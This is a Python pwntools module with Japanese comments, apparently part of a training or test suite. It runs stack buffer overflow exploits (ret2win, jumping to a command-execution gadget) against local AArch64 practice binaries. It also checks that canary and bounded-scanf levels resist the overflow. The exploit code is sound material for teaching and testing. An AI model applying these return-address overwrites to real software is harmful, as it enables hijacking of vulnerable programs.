"""期待どおり動くかだけを見る段階（1 / 4 / 7 / 8 / 9）"""
from .common import *  # noqa: F401,F403 —— 定数・起動・checksec・リークはここから
from .registry import LEVELS

def run_simple(level: int) -> bool:
    binary, use_aslr, _ = LEVELS[level]
    elf = ELF(f"./{binary}", checksec=False)

    if level == 8:
        # 番外: 溢れないことの確認。300 バイト流しても読み取りは 255 で切り詰められる。
        ok = True
        for size in (300, 4096):
            io = process(f"./{binary}", aslr=use_aslr)
            io.sendline(b"A" * size)
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
            st = io.poll()
            io.close()
            lens = [ln.split()[0] for ln in out.splitlines() if ln.startswith("len=")]
            hit = "len=255" in out and st == 0
            log.info(f"{size} バイト -> exit={st} 読み取り {lens} 切り詰め={'あり' if hit else 'なし'}")
            ok = ok and hit
        log.info("Lv8: scanf(\"%255s\") は必ず 255 文字で止まる")
        return ok

    if level == 9:
        # 番外: カナリアが付かないことの確認。落ちなければ期待どおり。
        io = process(f"./{binary}", aslr=use_aslr)
        io.sendline(b"A" * 300)
        io.shutdown("send")
        out = io.recvall(timeout=3)
        st = io.poll()
        log.info(f"exit status = {st}（0 が期待値）")
        print(out[-120:].decode(errors="replace"))
        return st == 0

    if level == 7:
        win = elf.symbols["win"]
        raw = p64(win)
        log.info(f"win = {win:#x}")
        if not clean(raw):
            log.failure("win のアドレスに空白バイトが入っている")
            return False
        io = process(f"./{binary}", aslr=use_aslr)
        io.sendline(b"A" * OFFSET + raw)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-300:])
        return "PWNED_RET2WIN_AARCH64" in out

    win = elf.symbols["gadget_exec_cmd"]
    raw = p64(win)
    log.info(f"gadget_exec_cmd = {win:#x}")

    io = process(f"./{binary}", aslr=use_aslr)
    io.sendline(b"A" * OFFSET + raw)
    io.shutdown("send")
    out = io.recvall(timeout=5).decode(errors="replace")

    if level == 4:
        st = io.poll()
        print(out[-200:])
        log.info(f"exit status = {st}")
        ok = st == -6 and "stack smashing" in out
        log.info("Lv4: 乗っ取り不可（カナリアで abort）" if ok else "Lv4: 想定と違う結果")
        return ok

    if not clean(raw):
        log.failure("ガジェットのアドレスに空白バイトが入っている")
        return False
    print(out[-300:])
    return "PWNED_AARCH64" in out
